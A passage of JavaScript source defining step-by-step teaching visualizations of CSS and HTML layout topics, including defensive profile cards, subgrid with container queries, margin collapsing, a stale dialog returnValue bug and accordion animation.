                    step("Input 2: a long name with underscores and no spaces. A flex item keeps <code>min-width: auto</code>, so it cannot shrink below that word.",
                        head(it("squashed 2.3x", "is-out"), it("one unbroken word", "is-act"), it("Edit", ""))),
                    step("The row is now wider than the card, and the button is pushed past the right edge of the screen.",
                        head(it("squashed 2.3x", "is-out"), it("too wide", "is-out"), it("pushed outside", "is-out"))),
                    step("Input 3: the label becomes <code>Kontoeinstellungen bearbeiten</code>. There is no <code>gap</code>, so <code>space-between</code> leaves <code>0px</code> when the row is full.",
                        codeHTML(css, { 2: "is-out" }),
                        head(it("squashed", "is-out"), it("touches button", "is-out"), it("German label", "is-act"))),
                    step("Input 4: the user sets text to <code>175%</code>. The heading needs more lines, but the row stays <code>72px</code> high and the text is cut or spills out.",
                        codeHTML(css, { 3: "is-out" }),
                        head(it("squashed", "is-out"), it("clipped", "is-out"), it("overlaps", "is-out"))),
                    step("Real users can hit all four at once. None of them appears in the design file.",
                        factRow("failures", [{ t: "squashed photo", c: "is-bad" }, { t: "overflow", c: "is-bad" }, { t: "no gap", c: "is-bad" }, { t: "clipped text", c: "is-bad" }])),
                    step("<b>Conclusion.</b> Fixed sizes, missing <code>gap</code>, no wrapping and uncropped images only work with mockup content.",
                        factRow("mockup data", [{ t: "fine", c: "is-done" }]),
                        factRow("real data", [{ t: "4 failures", c: "is-bad" }])),
                ]);
            }
            return trace([
                step("The same four hostile inputs: a tall portrait or a <code>404</code>, a <code>75</code>-character name, a German button label and <code>175%</code> text.",
                    head(it("600 x 1400 / 404", "is-act"), it("75-char name", "is-act"), it("German label", "is-act"))),
                step("The avatar gets a fixed <code>48px</code> square, <code>flex-shrink: 0</code> and <code>object-fit: cover</code>. The portrait is cropped, not squashed.",
                    codeHTML([".profile-avatar {", "  flex-shrink: 0; aspect-ratio: 1;", "  object-fit: cover; background: #1e293b;", "}"], { 2: "is-act" }),
                    head(it("cropped circle", "is-done"), it("75-char name", "is-act"), it("German label", "is-act"))),
                step("If the image returns <code>404</code>, the <code>#1e293b</code> background still holds a clean dark circle of the same size.",
                    head(it("dark circle", "is-done"), it("75-char name", "is-act"), it("German label", "is-act"))),
                step("The name column may shrink with <code>min-inline-size: 0</code>, and <code>overflow-wrap: break-word</code> splits the long word inside the card.",
                    codeHTML([".profile-bio {", "  flex: 1 1 14rem;", "  min-inline-size: 0;", "  overflow-wrap: break-word;", "}"], { 2: "is-act", 3: "is-act" }),
                    head(it("cropped", "is-done"), it("wraps inside", "is-done"), it("German label", "is-act"))),
                step("<code>gap: 0.75rem 1rem</code> keeps at least <code>16px</code> between items in one line.",
                    codeHTML([".profile-defensive {", "  display: flex; flex-wrap: wrap;", "  gap: 0.75rem 1rem;", "}"], { 2: "is-act" }),
                    head(it("cropped", "is-done"), it("wraps inside", "is-done"), it("16px away", "is-done"))),
                step("When the card is too narrow for the name's <code>14rem</code> and the long button, <code>flex-wrap</code> moves the button to a second line, <code>12px</code> below.",
                    factRow("line 1", [{ t: "avatar", c: "is-done" }, { t: "name", c: "is-done" }]),
                    factRow("line 2", [{ t: "Kontoeinstellungen bearbeiten", c: "is-act" }])),
                step("At <code>175%</code> text everything needs more height. <code>min-block-size: 72px</code> is only a minimum, so the header grows and nothing is clipped.",
                    factRow("height", [{ t: "72px minimum", c: "is-cmp" }, { t: "grows with content", c: "is-done" }]),
                    factRow("clipped text", [{ t: "none", c: "is-done" }])),
                step("<b>Conclusion.</b> A few defensive lines handle all four inputs at once: crop images, let text shrink and wrap, keep a gap and set minimum sizes, not fixed ones.",
                    head(it("cropped", "is-done"), it("wrapped", "is-done"), it("own space", "is-done"))),
            ]);
        },
    };

    VIZ["t45-app-shell-blueprint"] = {
        title: "End-to-End Production App Shell: Landmarks, @layer, Grid, subgrid & Top Layer",
        legend: [["lg-act", "layer being added"], ["lg-done", "in place"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                html: { x: 24, y: 20, w: 230, h: 44, label: "1. HTML landmarks", sub: "skip link, header, nav, main" },
                layer: { x: 284, y: 20, w: 230, h: 44, label: "2. @layer + tokens", sub: "reset to utilities" },
                shell: { x: 544, y: 20, w: 230, h: 44, label: "3. Grid page shell" },
                cards: { x: 140, y: 132, w: 240, h: 46, label: "4. Cards", sub: "subgrid + @container" },
                top: { x: 430, y: 132, w: 240, h: 46, label: "5. Overlays", sub: "dialog, popover, anchor" },
            };
            const edges = [
                { a: "html", b: "layer" }, { a: "layer", b: "shell" },
                { a: "shell", b: "cards" }, { a: "shell", b: "top" },
            ];
            const step = (n, e, note) => ({ stage: scene(W, H, nodes, edges, { n, e }), note });
            const d = "n-done";
            return trace([
                step({}, {}, "A monitoring dashboard is built in five layers. Each layer of the platform has one job, so one can change without breaking the others."),
                step({ html: "n-act" }, {}, "First the HTML: a skip link, <code>header</code>, <code>nav</code>, <code>main id=\"main\" tabindex=\"-1\"</code> and a <code>role=\"status\"</code> region. It already works with keyboard and screen reader."),
                step({ html: d, layer: "n-act" }, { "html>layer": "e-act" }, "Then the cascade order: <code>@layer reset, tokens, base, components, utilities</code>. A later layer beats an earlier one, whatever the specificity."),
                step({ html: d, layer: "n-act" }, { "html>layer": "e-done" }, "The tokens layer sets <code>color-scheme: light dark</code> and colors with <code>light-dark()</code>, so both themes come from one set of names."),
                step({ html: d, layer: d, shell: "n-act" }, { "html>layer": "e-done", "layer>shell": "e-act" }, "The page shell is one column on phones. From <code>56rem</code> it becomes <code>240px minmax(0, 1fr)</code> with a sticky sidebar; <code>minmax(0, 1fr)</code> stops wide logs from widening the page."),
                step({ html: d, layer: d, shell: d, cards: "n-act" }, { "html>layer": "e-done", "layer>shell": "e-done", "shell>cards": "e-act" }, "Cards share header, body and footer rows with <code>subgrid</code>. The inner <code>.card-body</code> is the query container, so a card adapts to its own width."),
                step({ html: d, layer: d, shell: d, cards: d, top: "n-act" }, { "html>layer": "e-done", "layer>shell": "e-done", "shell>cards": "e-done", "shell>top": "e-act" }, "Menus use <code>popover</code> with anchor positioning and modals use <code>&lt;dialog&gt;</code>. They open in the top layer, above everything, with no <code>z-index</code> fight."),
                step({ html: d, layer: d, shell: d, cards: d, top: d }, { "html>layer": "e-done", "layer>shell": "e-done", "shell>cards": "e-done", "shell>top": "e-done" }, "Two more modes to check: in print the sidebar is hidden and the shell becomes a block; in forced colors the transparent borders and outlines become visible."),
                step({ html: d, layer: d, shell: d, cards: d, top: d }, { "html>layer": "e-done", "layer>shell": "e-done", "shell>cards": "e-done", "shell>top": "e-done" }, "<b>Conclusion.</b> Semantic HTML, ordered layers, a safe Grid shell, self-adapting cards and top-layer overlays each do one job, and together they make a resilient app."),
            ].map((f, i) => i === 7
                ? { stage: stackHTML(f.stage, factRow("also works in", [{ t: "print", c: "is-done" }, { t: "forced colors", c: "is-done" }])), note: f.note }
                : i === 8
                    ? { stage: stackHTML(f.stage, factRow("result", [{ t: "one job per layer", c: "is-done" }])), note: f.note }
                    : f));
        },
    };

    VIZ["q45-app-shell-integration"] = {
        title: "Resolving the subgrid + container-type: inline-size Containment Conflict",
        legend: [["lg-act", "current step"], ["lg-out", "subgrid lost"], ["lg-done", "both work"]],
        options: [
            { value: "split", label: "Optimal: Outer .metric-card (subgrid) -> Inner .card-body (@container)" },
            { value: "same", label: "Baseline Bug: subgrid + container-type on Same .metric-card" },
        ],
        build(opt = "split") {
            const step = (note, ...parts) => ({ stage: stackHTML(...parts), note });
            const rows = (a, b, ca, cb) => panesHTML([
                { title: "Card A", items: [{ text: "header " + a[0], cls: ca }, { text: "body " + a[1], cls: ca }, { text: "footer " + a[2], cls: ca }] },
                { title: "Card B", items: [{ text: "header " + b[0], cls: cb }, { text: "body " + b[1], cls: cb }, { text: "footer " + b[2], cls: cb }] },
            ]);
            const sub = [".metric-card {", "  display: grid;", "  grid-row: span 3;", "  grid-template-rows: subgrid;", "}"];
            const shared = ["64px", "120px", "32px"];
            if (opt === "same") {
                const bad = [".metric-card {", "  display: grid;", "  grid-row: span 3;", "  grid-template-rows: subgrid;", "  container-type: inline-size;", "}"];
                return trace([
                    step("Card A has a one-line title, card B a two-line title. With <code>subgrid</code> both cards use the parent's rows, so headers line up.",
                        codeHTML(sub, { 3: "is-act" }),
                        rows(shared, shared, "is-done", "is-done")),
                    step("Now the chart should adapt to the card width, so <code>container-type: inline-size</code> is added to the same <code>.metric-card</code>.",
                        codeHTML(bad, { 4: "is-act" })),
                    step("A query container starts an independent formatting context. Its inside layout is sealed off from the parent.",
                        codeHTML(bad, { 4: "is-act" }),
                        factRow("card", [{ t: "independent context", c: "is-act" }])),
                    step("A sealed box cannot share the parent's row tracks, so <code>subgrid</code> has no effect. DevTools shows the computed rows as <code>none</code>.",
                        codeHTML(bad, { 3: "is-out", 4: "is-act" }),
                        factRow("computed", [{ t: "grid-template-rows: none", c: "is-bad" }])),
                    step("Each card now sizes its own rows. The two-line title makes card B's header taller.",
                        rows(["32px", "120px", "32px"], ["64px", "120px", "32px"], "is-cmp", "is-out")),
                    step("The bodies start at different heights. There is no error message, the rows just stop lining up.",
                        factRow("body starts at", [{ t: "A: 32px", c: "is-bad" }, { t: "B: 64px", c: "is-bad" }])),
                    step("The fix: keep <code>subgrid</code> on the card and move <code>container-type</code> one level in, to <code>.card-body</code>.",
                        codeHTML([".metric-card { grid-template-rows: subgrid }", ".card-body   { container-type: inline-size }"], { 0: "is-done", 1: "is-done" })),
                    step("<b>Conclusion.</b> One element cannot be both a row subgrid and an inline-size container. Give the two jobs to two elements.",
                        factRow("same element", [{ t: "subgrid lost", c: "is-bad" }]),
                        factRow("two elements", [{ t: "both work", c: "is-done" }])),
                ]);
            }
            const tree = ["<article class=\"metric-card\">", "  <header>...</header>", "  <div class=\"card-body\">chart</div>", "  <footer>...</footer>", "</article>"];
            return trace([
                step("We want two things: rows that line up across cards, and a chart that reacts to the card's width. We use two elements for two jobs.",
                    codeHTML(tree, { 0: "is-act", 2: "is-act" })),
                step("The outer <code>.metric-card</code> spans <code>3</code> parent rows and takes them over with <code>subgrid</code>. It has no containment.",
                    codeHTML(sub, { 2: "is-act", 3: "is-act" })),
                step("Card B has a longer title. The shared header row grows for both cards, so bodies and footers start at the same height.",
                    rows(shared, shared, "is-done", "is-done")),
                step("The inner <code>.card-body</code> sits in row 2 and becomes the query container. It is only as wide as the card.",
                    codeHTML([".card-body {", "  container: card-body / inline-size;", "}"], { 1: "is-act" }),
                    rows(shared, shared, "is-done", "is-done")),
                step("A narrow card, <code>18rem</code> of body width: the query is false, so the legend stays under the chart.",
                    factRow("body width", [{ t: "18rem", c: "is-cmp" }]),
                    factRow(">= 20rem ?", [{ t: "no", c: "is-cmp" }]),
                    factRow("chart", [{ t: "legend below", c: "is-act" }])),
                step("A wide card, <code>26rem</code>: the query is true and the legend moves to a <code>120px</code> side column.",
                    codeHTML(["@container card-body (inline-size >= 20rem) {", "  .chart-layout { grid-template-columns: 1fr 120px }", "}"], { 1: "is-done" }),
                    factRow("chart", [{ t: "chart | 120px legend", c: "is-done" }])),
                step("A card menu with <code>popover=\"auto\"</code> opens in the top layer, so containment and grid cells cannot cut it off. <code>anchor-scope</code> keeps each card's anchor name separate.",
                    factRow("menu", [{ t: "top layer", c: "is-done" }, { t: "anchor-scope: --card-menu", c: "is-act" }])),
                step("<b>Conclusion.</b> Outer card for <code>subgrid</code>, inner body for <code>@container</code>, top layer for the menu. Each feature has its own element and they do not fight.",
                    factRow("rows aligned", [{ t: "yes", c: "is-done" }]),
                    factRow("chart adapts", [{ t: "yes", c: "is-done" }]),
                    factRow("menu not clipped", [{ t: "yes", c: "is-done" }])),
            ]);
        },
    };

    /* ======================================================================
       ADDITIONAL QUESTION WALKTHROUGHS
       ====================================================================== */

    VIZ["q07-margin-group"] = {
        title: "Five Touching Margins Become One Gap of 50px",
        legend: [["lg-act", "margin being added to the group"], ["lg-done", "largest margin so far"], ["lg-cmp", "already in the group"]],
        build() {
            const parts = [
                [".a bottom", 30, "the bottom margin of <code>.a</code> starts the group"],
                [".empty top", 20, "<code>.empty</code> has no height, padding or border, so its top margin touches the group"],
                [".empty bottom", 20, "its bottom margin touches its own top margin: an empty box collapses through itself"],
                [".parent top", 10, "the top margin of <code>.parent</code> is next"],
                [".child top", 50, "<code>.child</code> is the first child, and <code>.parent</code> has no padding or border, so this margin joins too"],
            ];
            const frames = parts.map(([, , why], i) => {
                const seen = parts.slice(0, i + 1);
                const max = Math.max(...seen.map((p) => p[1]));
                return {
                    stage: stackHTML(
                        rowHTML("group", seen.map(([name, px], j) => ({ t: name + ": " + px + "px", c: j === i ? "is-act" : px === max ? "is-done" : "is-cmp" }))),
                        rowHTML("gap now", [{ t: "max(" + seen.map((p) => p[1]).join(", ") + ") = " + max + "px", c: "is-done" }])
                    ),
                    note: "Margin " + (i + 1) + ": " + why + ". The gap is the largest value, <code>" + max + "px</code>.",
                };
            });
            frames.push({
                stage: rowHTML("result", [{ t: "bottom of .a", c: "is-cmp" }, { t: "50px gap", c: "is-done" }, { t: "top of .parent = top of .child", c: "is-cmp" }]),
                note: "<b>Conclusion.</b> Touching margins form one group and only the largest counts: <code>50px</code>, not <code>130px</code>. With <code>display: flow-root</code> on <code>.parent</code> the last margin stays inside and the gap is <code>30px</code>.",
            });
            return frames;
        },
    };

    VIZ["q20-stale-return-value"] = {
        title: "Dialog Reuse: The Answer From Last Time Is Still There",
        legend: [["lg-act", "current step"], ["lg-out", "wrong action"], ["lg-done", "safe"]],
        options: [
            { value: "safe", label: "Optimal: reset returnValue before showModal()" },
            { value: "stale", label: "Baseline: trust returnValue" },
        ],
        build(opt = "safe") {
            const safe = opt === "safe";
            const head = ["event", "returnValue", "pendingId", "deleted"];
            const step = (row, chip, c, note) => ({
                stage: stackHTML(
                    dataGridHTML([head, row], { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head", "1,0": "is-act", "1,1": c }),
                    rowHTML("dialog", [{ t: chip, c }])
                ),
                note,
            });
            const open = "open";
            const shut = "closed";
            if (safe) {
                return [
                    step(["page load", '""', "null", "[]"], shut, "is-cmp", "One dialog is reused for every cluster. <code>returnValue</code> is <code>\"\"</code> and no cluster ID is waiting."),
                    step(["ask cluster-a", '""', '"cluster-a"', "[]"], open, "is-act", "The open function stores the ID, sets <code>returnValue = \"\"</code> and calls <code>showModal()</code>."),
                    step(["click Delete", '"delete"', '"cluster-a"', "[]"], shut, "is-act", "The button's <code>value</code> becomes <code>returnValue</code> and the dialog closes. The <code>close</code> event fires."),
                    step(["close handler", '"delete"', "null", '["cluster-a"]'], shut, "is-done", "The handler takes the ID, clears <code>pendingId</code>, sees <code>\"delete\"</code> and deletes <code>cluster-a</code>."),
                    step(["idle", '"delete"', "null", '["cluster-a"]'], shut, "is-cmp", "After closing, the property still holds <code>\"delete\"</code>. Nothing clears it by itself."),
                    step(["ask cluster-b", '"" (reset)', '"cluster-b"', '["cluster-a"]'], open, "is-done", "Before the second opening the code writes <code>\"\"</code> again. The old answer is gone."),
                    step(["press Escape", '""', '"cluster-b"', '["cluster-a"]'], shut, "is-act", "<code>Escape</code> closes the dialog and brings no value, so <code>returnValue</code> stays <code>\"\"</code>."),
                    step(["close handler", '""', "null", '["cluster-a"]'], shut, "is-done", "The handler sees <code>\"\"</code>, which is not <code>\"delete\"</code>, so <code>cluster-b</code> is kept. The pending ID is cleared."),
                    step(["result", '""', "null", '["cluster-a"]'], "cluster-b still running", "is-done", "<b>Conclusion.</b> Reset <code>returnValue</code> before every opening and accept only <code>\"delete\"</code> as consent. The server must still check the permission."),
                ];
            }
            return [
                step(["page load", '""', "-", "[]"], shut, "is-cmp", "One dialog is reused for every cluster. At first <code>returnValue</code> is an empty string."),
                step(["ask cluster-a", '""', "-", "[]"], open, "is-act", "The code calls <code>showModal()</code> and does not touch <code>returnValue</code>. On the first use it is still empty."),
                step(["click Delete", '"delete"', "-", "[]"], shut, "is-act", "The button inside <code>&lt;form method=\"dialog\"&gt;</code> writes its <code>value</code> into <code>returnValue</code> and closes."),
                step(["close handler", '"delete"', "-", '["cluster-a"]'], shut, "is-done", "The handler reads <code>\"delete\"</code> and deletes <code>cluster-a</code>. This is what the user wanted."),
                step(["idle", '"delete"', "-", '["cluster-a"]'], shut, "is-cmp", "The dialog is closed, but the property keeps the value <code>\"delete\"</code>."),
                step(["ask cluster-b", '"delete" (old)', "-", '["cluster-a"]'], open, "is-out", "<code>showModal()</code> does not reset it. A new question is on screen with the old answer still stored."),
                step(["press Escape", '"delete" (old)', "-", '["cluster-a"]'], shut, "is-out", "The user says no with <code>Escape</code>. By the HTML standard this leaves <code>returnValue</code> unchanged."),
                step(["close handler", '"delete" (old)', "-", '["cluster-a", "cluster-b"]'], "cluster-b deleted", "is-out", "The handler reads <code>\"delete\"</code> and cannot tell that it is old. <code>cluster-b</code> is deleted although the user cancelled."),
                step(["result", '"delete"', "-", '["cluster-a", "cluster-b"]'], "deleted without consent", "is-out", "<b>Conclusion.</b> A reused dialog remembers its last answer. Set <code>returnValue = \"\"</code> before each <code>showModal()</code>."),
            ];
        },
    };

    VIZ["q31-accordion-close"] = {
        title: "Closing a 100px Panel: max-height Guess vs Grid Rows",
        legend: [["lg-act", "limit that is animated"], ["lg-done", "visible height"], ["lg-out", "time with no visible change"]],
        options: [
            { value: "grid", label: "Optimal: grid-template-rows 1fr to 0fr" },
            { value: "max", label: "Baseline: max-height 1000px to 0" },
        ],
        build(opt = "grid") {
            const isMax = opt === "max";
            const frames = [0, 100, 200, 300, 360, 380, 400].map((ms) => {
                const limit = isMax ? 1000 * (1 - ms / 400) : 100 * (1 - ms / 400);
                const visible = Math.round(Math.min(100, limit));
                const idle = isMax && ms > 0 && visible === 100;
                return {
                    stage: stackHTML(
                        rowHTML("time", [{ t: ms + "ms of 400ms", c: "is-act" }]),
                        rowHTML(isMax ? "max-height" : "row height", [{ t: Math.round(limit) + "px", c: "is-act" }]),
                        rowHTML("user sees", [{ t: visible + "px", c: idle ? "is-out" : "is-done" }])
                    ),
                    note: isMax
                        ? ms === 0
                            ? "The user clicks. The limit starts at <code>1000px</code>, but the content is only <code>100px</code> high."
                            : idle
                                ? "The limit is <code>" + Math.round(limit) + "px</code>, still not below the content height. Nothing moves on the screen."
                                : "Only now is the limit below <code>100px</code>. The whole visible movement must fit into the last 40ms."
                        : ms === 0
                            ? "The user clicks. The row is <code>1fr</code>, which is exactly the content height: <code>100px</code>."
                            : "The row shrinks with the time: <code>" + visible + "px</code> are visible after <code>" + ms + "ms</code>.",
                };
            });
            frames.push({
                stage: rowHTML("result", [isMax ? { t: "360ms delay + 40ms snap", c: "is-out" } : { t: "400ms of even movement", c: "is-done" }]),
                note: isMax
                    ? "<b>Conclusion.</b> The browser animates the limit, not the content. With a guess of <code>1000px</code>, 90% of the closing time shows no change."
                    : "<b>Conclusion.</b> <code>1fr</code> to <code>0fr</code> starts at the real height, so every millisecond is visible and no guess is needed.",
            });
            return frames;
        },
    };
});
